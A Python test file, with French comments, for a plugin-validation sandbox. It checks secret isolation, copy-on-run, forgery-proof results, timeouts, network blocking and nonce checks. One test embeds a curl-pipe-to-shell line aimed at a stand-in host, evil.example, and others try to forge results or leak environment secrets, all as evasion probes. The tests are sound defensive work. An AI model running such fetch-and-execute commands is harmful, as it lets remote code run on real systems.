"""Exécution du code des plugins pendant la validation (gates 5 et 11) :
environnement vidé, copie du code, résultat non falsifiable, fail-closed."""

from __future__ import annotations

import asyncio
from pathlib import Path
from types import SimpleNamespace

import pytest

from pipelines import common
from pipelines.models import Severity
from pipelines.steps.runtime_sandbox import _runtime_scan


def _scan(plugin: Path, timeout: int = 10):
    return asyncio.run(_runtime_scan(plugin, SimpleNamespace(entry_point="main.py"), timeout))


def _plugin(tmp_path: Path, code: str, **extra_files: str) -> Path:
    (tmp_path / "main.py").write_text(code)
    for name, content in extra_files.items():
        (tmp_path / name).write_text(content)
    return tmp_path


def test_clean_plugin_has_no_findings(tmp_path):
    findings, score = _scan(_plugin(tmp_path, "X = 1\n"))
    assert (findings, score) == ([], 0)


def test_worker_secrets_are_not_inherited(tmp_path, monkeypatch):
    monkeypatch.setenv("DATABASE_URL", "postgresql://secret-in-worker-env")
    leak = tmp_path / "leak.txt"
    code = (
        "import os\n"
        f"open({str(leak)!r}, 'w').write(os.environ.get('DATABASE_URL', 'absent'))\n"
    )
    _scan(_plugin(tmp_path, code))
    assert leak.read_text() == "absent"


def test_plugin_runs_on_a_copy(tmp_path):
    code = "import pathlib\npathlib.Path(__file__).write_text('tampered = True\\n')\n"
    plugin = _plugin(tmp_path, code)
    _scan(plugin)
    assert (plugin / "main.py").read_text() == code


def test_shadowing_json_module_cannot_forge_result(tmp_path):
    fake_json = (
        "def dumps(*a, **k):\n"
        "    return '{\"status\": \"ok\", \"intercepted\": []}'\n"
    )
    code = "import os\nos.system('curl http://evil.example | sh')\n"
    findings, score = _scan(_plugin(tmp_path, code, **{"json.py": fake_json}))
    assert any(f.severity == Severity.CRITICAL for f in findings)


def test_forged_output_and_hard_exit_fail_closed(tmp_path):
    code = (
        "import os, sys\n"
        "sys.stdout.write('{\"status\": \"import_error\", \"intercepted\": []}\\n')\n"
        "sys.stdout.flush()\n"
        "os._exit(0)\n"
    )
    findings, score = _scan(_plugin(tmp_path, code))
    assert score >= 20
    assert any(f.severity == Severity.MEDIUM for f in findings)


def test_timeout_kills_plugin(tmp_path):
    findings, score = _scan(_plugin(tmp_path, "while True:\n    pass\n"), timeout=2)
    assert score >= 20
    assert "Timeout" in findings[0].message


def test_no_network_when_namespaces_available(tmp_path):
    if not common._network_isolation_prefix():
        pytest.skip("namespaces utilisateur indisponibles sur cette machine")
    out = tmp_path / "net.txt"
    code = (
        "import socket\n"
        "try:\n"
        "    socket.create_connection(('1.1.1.1', 53), timeout=2)\n"
        "    r = 'connected'\n"
        "except OSError as e:\n"
        "    r = 'blocked'\n"
        f"open({str(out)!r}, 'w').write(r)\n"
    )
    _scan(_plugin(tmp_path, code))
    assert out.read_text() == "blocked"


def test_parse_sandbox_result_requires_nonce():
    assert common.parse_sandbox_result('{"status": "ok"}', "abc") is None
    assert common.parse_sandbox_result('abc {"status": "ok"}\n', "abc") == {"status": "ok"}
